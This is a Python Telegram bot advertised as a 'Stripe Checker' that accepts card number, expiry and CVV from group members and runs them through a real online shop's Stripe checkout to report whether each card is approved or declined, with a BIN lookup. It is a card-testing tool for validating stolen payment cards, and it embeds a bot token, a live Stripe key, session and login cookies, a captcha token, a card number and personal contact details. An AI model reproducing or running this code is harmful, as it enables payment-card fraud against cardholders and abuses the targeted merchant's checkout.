import requests
import telebot
import time
import re

# ================== CONFIG ==================
TOKEN = "8481851301:AAEGYp7Uq4hCUKjKJvPS0euZHmjo9zQKT88"   # replace with your bot token
bot = telebot.TeleBot(TOKEN)
OWNER = "Real_Stocky"      # your username (no @)
ALLOWED_GROUP_ID = -1002215367725   # replace with your group id
COOLDOWN = 30  # seconds

# Track last use times
last_used = {}

# ================== BIN INFO ==================
def get_bin_info(bin_number):
    try:
        r = requests.get(f"https://api.voidex.dev/api/bin?bin={bin_number}", timeout=5)
        if r.status_code == 200:
            data = r.json()
            bank = data.get("bank", "Unknown Bank")
            brand = data.get("brand", "Unknown Brand")
            level = data.get("level", "Unknown Level")
            card_type = data.get("type", "Unknown Type")
            country = data.get("country", "Unknown Country")
            return bank, brand, level, card_type, country
        return "Unknown Bank", "Unknown Brand", "Unknown Level", "Unknown Type", "Unknown Country"
    except:
        return "Unknown Bank", "Unknown Brand", "Unknown Level", "Unknown Type", "Unknown Country"


# ================== COMMANDS ==================
@bot.message_handler(commands=['start'])
def send_welcome(message):
    if message.chat.type == "private":
        bot.send_message(message.chat.id, "❌ This bot only works inside the group.")
        return
    bot.send_message(message.chat.id, f"👋 Welcome to the Stripe Checker bot!\n\nUse /chk CC|MM|YY|CVV inside this group.\nManaged by @{OWNER}", parse_mode="HTML")


@bot.message_handler(commands=['chk'])
def check_card(message):
    # Only allow in group
    if message.chat.id != ALLOWED_GROUP_ID:
        bot.reply_to(message, "❌ This command only works in the official group.")
        return

    user_id = message.from_user.id
    now = time.time()

    # Check cooldown
    if user_id in last_used and now - last_used[user_id] < COOLDOWN:
        wait = COOLDOWN - int(now - last_used[user_id])
        bot.reply_to(message, f"⏳ Please wait {wait}s before using again.")
        return
    last_used[user_id] = now

    try:
        card_input = message.text.split()[1]
        n, mm, yy, cvc = card_input.strip().split("|")
        if len(yy) == 2:
            yy = f"20{yy}"

        processing_msg = bot.send_message(
            message.chat.id, "🔄 Checking Stripe Gateway...", parse_mode="HTML"
        )

        # --- Stripe Request (replace with your gateway logic) ---
        headers = {
    'authority': 'api.stripe.com',
    'accept': 'application/json',
    'accept-language': 'en-US,en;q=0.9',
    'content-type': 'application/x-www-form-urlencoded',
    'origin': 'https://js.stripe.com',
    'referer': 'https://js.stripe.com/',
    'sec-ch-ua': '"Chromium";v="137", "Not/A)Brand";v="24"',
    'sec-ch-ua-mobile': '?1',
    'sec-ch-ua-platform': '"Android"',
    'sec-fetch-dest': 'empty',
    'sec-fetch-mode': 'cors',
    'sec-fetch-site': 'same-site',
    'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36',
}

        data = 'referrer=https%3A%2F%2Fcandychopsx.co.uk&type=card&owner[name]=Mark+Henry&owner[address][line1]=42+Millbrook+Crescent&owner[address][city]=Ashford&owner[address][postal_code]=TN24+8XZ&owner[address][country]=GB&owner[email]=stockkidofficial%40gmail.com&owner[phone]=%2B44+1634+555+827&card[number]=5275150052063062&card[cvc]=201&card[exp_month]=08&card[exp_year]=26&guid=598be961-caa2-4cba-a0cf-0cfef1dbc760eedc41&muid=8632dc6b-7e9e-42fd-bb7f-9f6f3d7ffeb64fe7b5&sid=43f7018b-4d6d-4dde-a24e-0d3c9078ce11f81f5d&payment_user_agent=stripe.js%2F7f2f5e81db%3B+stripe-js-v3%2F7f2f5e81db%3B+split-card-element&time_on_page=49999&radar_options[hcaptcha_token]=P1_eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJwZCI6MCwiZXhwIjoxNzU1NzczNzAwLCJjZGF0YSI6Im0rMzZQSGpmbForb1N3T09QNm4vN3BEN2tpS2lJL0NFYllmYXhLa1VDL1ROdmRibHVvYWxvS1lNbW5LVWFWRWJyWDNGa3I5OG5DblBUOWJ2MGlTYWtPMmxHNHNldzZQMkFoWTU1TnNvZnQ5c3dYWFFTRjU5NHdYVXMxN3BudE1FTyt6R25mRmkyKy96WDUxWVgvNEIrMDViNDRFTTRWd3FpWVR4bzNJbTVTcFdXWmF5OTNWd1NGdUY2eWVSNjYrNy8wTk9VQ3daRnZOMTBDOVIiLCJwYXNza2V5IjoibVBnc3Y3RjZuOHYxUkVhenMySjVvekgvTTN3c2JFdzJzSy9vZkpKc3c3M2JLQithcWZMKzlMaU0zNXFhY01kRmJ0clR4Mkd1WS9HaVd5bHlzZHZvOFlnY3NQMzBBbmhWR2thZmpVNWdHczZNQSswakVvMHBlNTVFNTlRdWkrNVZPOVV6SDdFYTk3bjFLbUF2dHR2bGRncXd0V245OVE4YXBjN1hxWTRyeXRJZ2hEUGpqNk1JeXR4WVpWSERySGZPSXhxeFBGc05TbHFjWlJIVWZqUkVtN1NGdUJBc2NpdjhTWVVrSGZvMUY2Z2FrdFJGVmRKdW5TMDQ0RlJqS2xSMVZRclh3eDFHSFhuRlZuTlZ2bnhCNlNIQXNYVVlKRnJNNS9UTGkxOEZ0UG9NOVVUQmI1bFdvYzJhQXU3VnVSd0oxbkw5eHJXRERid3M2MUhVNGxVL2VVWHYrTGtjbEw0Ukp1MEF3Uno1MzcybkRVd2tiemRTbXVPeW1UaUZqMGIwZE5zdFlScStUcXRjNnVmWHpZV0lrMTBxNEdkUWpXa1gvZUFnZy92b0cyeDR5Q2ZUa1pabUFtSHNBVWhLNVk1OXZRR2d5WGFTV0dKNENhUFJuVXlVZjdVazIrZjZPUUlxMVdrR0E5Zy9Md2tYL1I2OVhUMFpxeDFhTzl2Umc2cmJjdmFpVjdvOVpSaW5BNG9TdjVkaGYzYm9tZjhjUk00SGE3QTU0U1lzeTdnQ3hRend5aDZxeVh6V3lQZDFKVlZwbkV5ZnNpSTlSSDI1RTB6cW5oWFpZVEhOb0RKNlMrbHpRWGhBNGlJMklRc2tHdVlxVnJXcDg3QTcrMHVtWVViUzlzWitDUGtoVy9XaWc0dm9Nekt6V2c3d3JMM1dOZDRkVG1mWFZtVHdoTlc5REJCVkkzMnhZQ2xZMFppL3pJbzkxazA3cllGYldCQkJjcGJqYVYrcGxaNzJuN2I4d0ZSUmhXOWVjMTVhLzMycDFrSHJFRWdEMG91bjRudUV6TENFU0ptNEdHd1ptamt3SlBaSzFLMDVoZ2ZOaWJOaXFTZEJ0Wk10TlVlK3VSQ1Npb3hGZHJ0d2x0S2pRQlJvUDdQSHRpM1dXSjhrRTlid2d6NkEyclhtZlptYWZCQ2NWNlc3VjlhQ3RiWVgyY0N2bmQ1UG1nUlM5b1BCc0VwZXBzRlRWSUgzVVRZR09xcmpDV1psU0JTemFnMGxRekpEeVhZNVFVZXB2NXJMWkV0RlNTOXBPUXJXYWh5clltQy9mY3BMd281QnRrRU12RWdlUSt3KzNvMk8vS0s3cFNBTnEvVW9IYTE2dzZ5UCtjTlVaN0ZQSEkwQ0RmaVA2ZFFaMEFEQWhOM1NTZ1gxQ0pQUjdqVGlReDBkN2V4ZW1pTTEvWGNFN0VpQ24wTS85N2hXU1R3YjgxQTcxNHBvcHFHTVhwQkZpWVVPNEdLVFBDdVZadTlDTEV4RWZMTDBrZlEvZWZzTk91a09XNGFwRm1IWW01WkJIOU5mb2VXYmRhRkR5UmhmRFhZOXFIQlJvNkI2NVdZWUdkZmtiTVkwa1JvUDFXcmxrclp4UjNTbUgrZE9YYjlzMUt2N0l6UnNrS2Y4RldsVGZBTzRENENkeXRVcUtMTmp0SEVxMUdmMnl3MkhqbHhKVHo3bHVMOUM5RFh3ZjFGYlE0aE5VVnB6S2ZGOFlwdTQ0bkdKN3lFTGdxQ2MrZTcrcHRhT29XK3dTSDg2aElIVW5Ic1RmU3lZYmY5dTMzNVFBOFBJVWxhdEZaYnhoSHpLeE1HVnBPZW44M0dVVkpIOXhiY1Zidm9iOXJUbm9OYktOYmdIek5XaFRiUHVla1ovbUp1RW51NDNSaVRTQ1h1bk9qTXNWelh2dS9MdWVyV1JnOTRVNGwya2F1OWRPTW5pM2JHM2hGUTlQY3J1K21MZUtvczlhdU5EbVlnT0EyLzFtWThjS0FPTnV3aVIzT281cUxkNUxSQ3FxRWl6Wm4xVGZETjJ0TG1iZ2JMNzlUcHNsTHlzQTFYK29KbFA5N0ttNnVnZ3NhMFR3NVNSejQrUmhoYVhoQ3lVODEraUppcjhPQ1Zrd0dVQnZjdHlidmRTTWxMY0ZxZjdjVWhGRC9iR0NyeHZjVDJHMHZQUDJXVzljSW85WnVDMCsrMy9mVnVWSklCV25uWVZVVW5wNFhPN0VVWWNOYjEvdzVjenU0blRsWXc1aGZyK3FJblBaenJmZ2kySG8ycWczMk50KzhObk40d2g1b3lYQWNVTVBqWDJKbUdaZWJSakZBOUYrSjYzSitXekFHUUlpNWN4K3R1bXZ0Q2lPelVFMFRoSCIsImtyIjoiMzRkMzMxIiwic2hhcmRfaWQiOjI1OTE4OTM1OX0.yBbF93r1PZlakGQKBX8JcbAUgX6ljQiNHwcXvlBT_Xc&key=pk_live_51JZDzgLH8QSqTaIxl2BgwIeQDEYI8kHMyTVj0Sq1ABkUtapGTU0avuACJ677PYM5DPGA1O9z4JVWPiJMvPrC8ei500wMx7eAbf'

        response = requests.post('https://api.stripe.com/v1/sources', headers=headers, data=data)



        id = (response.json()['id'])


#import requests

        cookies = {
    'pys_first_visit': 'true',
    'pysTrafficSource': 'direct',
    'pys_landing_page': 'https://candychopsx.co.uk/my-account/add-payment-method/',
    'last_pysTrafficSource': 'direct',
    'last_pys_landing_page': 'https://candychopsx.co.uk/my-account/add-payment-method/',
    '_fbp': 'fb.2.1755230770783.88021372477804830',
    '__stripe_mid': '8632dc6b-7e9e-42fd-bb7f-9f6f3d7ffeb64fe7b5',
    'mailchimp_landing_site': 'https%3A%2F%2Fcandychopsx.co.uk%2Fwp-admin%2Fadmin-ajax.php%3Faction%3Dmailchimp_set_user_by_email%26email%3Dstockkidofficial%40gmail.com%26mc_language%3Den',
    'mailchimp_user_email': 'stockkidofficial%40gmail.com',
    'wordpress_logged_in_faacab25197e5fd8e547809a1342144b': 'bhiwani19%7C1756440391%7CI4tEtWu7432gzDyEMwIs9WHAGPO3CWRuomKjgYE37vb%7Cd643ee59a1df3fad5f4d54f32045f51f62ae6a99f2766918b9bdf6f4b3603939',
    'wp_woocommerce_session_faacab25197e5fd8e547809a1342144b': '1576%7C%7C1755853189%7C%7C1755849589%7C%7C1b325836b1ed8800935f028d02d79b39',
    'woocommerce_items_in_cart': '1',
    'woocommerce_cart_hash': '596368084cfcec7e951571e4b4904b97',
    'pys_session_limit': 'true',
    'pys_start_session': 'true',
    '__stripe_sid': '43f7018b-4d6d-4dde-a24e-0d3c9078ce11f81f5d',
}

        headers = {
    'authority': 'candychopsx.co.uk',
    'accept': 'application/json, text/javascript, */*; q=0.01',
    'accept-language': 'en-US,en;q=0.9',
    'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
    # 'cookie': 'pys_first_visit=true; pysTrafficSource=direct; pys_landing_page=https://candychopsx.co.uk/my-account/add-payment-method/; last_pysTrafficSource=direct; last_pys_landing_page=https://candychopsx.co.uk/my-account/add-payment-method/; _fbp=fb.2.1755230770783.88021372477804830; __stripe_mid=8632dc6b-7e9e-42fd-bb7f-9f6f3d7ffeb64fe7b5; mailchimp_landing_site=https%3A%2F%2Fcandychopsx.co.uk%2Fwp-admin%2Fadmin-ajax.php%3Faction%3Dmailchimp_set_user_by_email%26email%3Dstockkidofficial%40gmail.com%26mc_language%3Den; mailchimp_user_email=stockkidofficial%40gmail.com; wordpress_logged_in_faacab25197e5fd8e547809a1342144b=bhiwani19%7C1756440391%7CI4tEtWu7432gzDyEMwIs9WHAGPO3CWRuomKjgYE37vb%7Cd643ee59a1df3fad5f4d54f32045f51f62ae6a99f2766918b9bdf6f4b3603939; wp_woocommerce_session_faacab25197e5fd8e547809a1342144b=1576%7C%7C1755853189%7C%7C1755849589%7C%7C1b325836b1ed8800935f028d02d79b39; woocommerce_items_in_cart=1; woocommerce_cart_hash=596368084cfcec7e951571e4b4904b97; pys_session_limit=true; pys_start_session=true; __stripe_sid=43f7018b-4d6d-4dde-a24e-0d3c9078ce11f81f5d',
    'origin': 'https://candychopsx.co.uk',
    'referer': 'https://candychopsx.co.uk/checkout/',
    'sec-ch-ua': '"Chromium";v="137", "Not/A)Brand";v="24"',
    'sec-ch-ua-mobile': '?1',
    'sec-ch-ua-platform': '"Android"',
    'sec-fetch-dest': 'empty',
    'sec-fetch-mode': 'cors',
    'sec-fetch-site': 'same-origin',
    'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36',
    'x-requested-with': 'XMLHttpRequest',
}

        params = {
    'wc-ajax': 'checkout',
}

        data = {
    'billing_first_name': 'Mark',
    'billing_last_name': 'Henry',
    'billing_company': '',
    'billing_country': 'GB',
    'billing_address_1': '42 Millbrook Crescent',
    'billing_address_2': '',
    'billing_city': 'Ashford',
    'billing_state': '',
    'billing_postcode': 'TN24 8XZ',
    'billing_phone': '+44 1634 555 827',
    'billing_email': 'stockkidofficial@gmail.com',
    'shipping_first_name': 'Mark',
    'shipping_last_name': 'Henry',
    'shipping_company': '',
    'shipping_country': 'GB',
    'shipping_address_1': '42 Millbrook Crescent',
    'shipping_address_2': '',
    'shipping_city': 'Ashford',
    'shipping_state': '',
    'shipping_postcode': 'TN24 8XZ',
    'order_comments': '',
    'shipping_method[0]': 'table_rate:5:2',
    'payment_method': 'stripe',
    'wc-stripe-payment-token': 'new',
    'wc-stripe-new-payment-method': 'true',
    'terms': 'on',
    'terms-field': '1',
    'woocommerce-process-checkout-nonce': '8197becdbd',
    '_wp_http_referer': '/?wc-ajax=update_order_review',
    'pys_utm': 'utm_source:undefined|utm_medium:undefined|utm_campaign:undefined|utm_term:undefined|utm_content:undefined',
    'pys_utm_id': 'fbadid:undefined|gadid:undefined|padid:undefined|bingid:undefined',
    'pys_browser_time': '16-17|Thursday|August',
    'pys_landing': 'https://candychopsx.co.uk/my-account/add-payment-method/',
    'pys_source': 'direct',
    'pys_order_type': 'normal',
    'last_pys_landing': 'https://candychopsx.co.uk/my-account/add-payment-method/',
    'last_pys_source': 'direct',
    'last_pys_utm': 'utm_source:undefined|utm_medium:undefined|utm_campaign:undefined|utm_term:undefined|utm_content:undefined',
    'last_pys_utm_id': 'fbadid:undefined|gadid:undefined|padid:undefined|bingid:undefined',
    f'stripe_source': {id},
}

        response = requests.post('https://candychopsx.co.uk/', params=params, cookies=cookies, headers=headers, data=data)

        stripe_json = response.json()
        msg = str(stripe_json).lower()
        response_data = response.json()

# Get the high-level result
        result = response_data.get("result")   # "success" or "failure"

# Get the error/success message (strip HTML tags)

        raw_message = response_data.get("messages", "")
        clean_message = re.sub(r"<.*?>", "",raw_message).strip()
        if "error" in msg or "declined" in msg:
            response_text = "❌ Declined"
        elif "id" in stripe_json:
            response_text = "✅ Approved (Generated Payment Method)"
        else:
            response_text = f"⚠️ Unknown\n{stripe_json}"

        # --- BIN Lookup ---
        bin_number = n[:6]
        bank, brand, level, card_type, country = get_bin_info(bin_number)

        elapsed = round(time.time() - now, 2)
        checker = f"@{message.from_user.username}" if message.from_user.username else message.from_user.first_name

        final_msg = (
    "🔥 <b>Stripe 10$</b> 🔥\n"
    f"💳 <b>Card:</b> <code>{n}|{mm}|{yy}|{cvc}</code>\n"
    f"📝 <b>Result:</b> {result}\n"
    f"📩 <b>Message:</b> {clean_message or 'No message'}\n\n"
    f"🏦 <b>Bank:</b> {bank}\n"
    f"💳 <b>Scheme:</b> {brand}\n"
    f"⭐ <b>Level:</b> {level}\n"
    f"📌 <b>Type:</b> {card_type}\n"
    f"🌍 <b>Country:</b> {country}\n\n"
    f"⏱ <b>Time:</b> {elapsed}s\n"
    f"👨‍💻 <b>Checked by:</b> {checker}"
)

        bot.edit_message_text(
            chat_id=message.chat.id,
            message_id=processing_msg.message_id,
            text=final_msg,
            parse_mode="HTML"
        )

    except Exception as e:
        bot.reply_to(message, f"❌ Error: {e}")


print("🤖 Bot started...")
bot.polling(none_stop=True)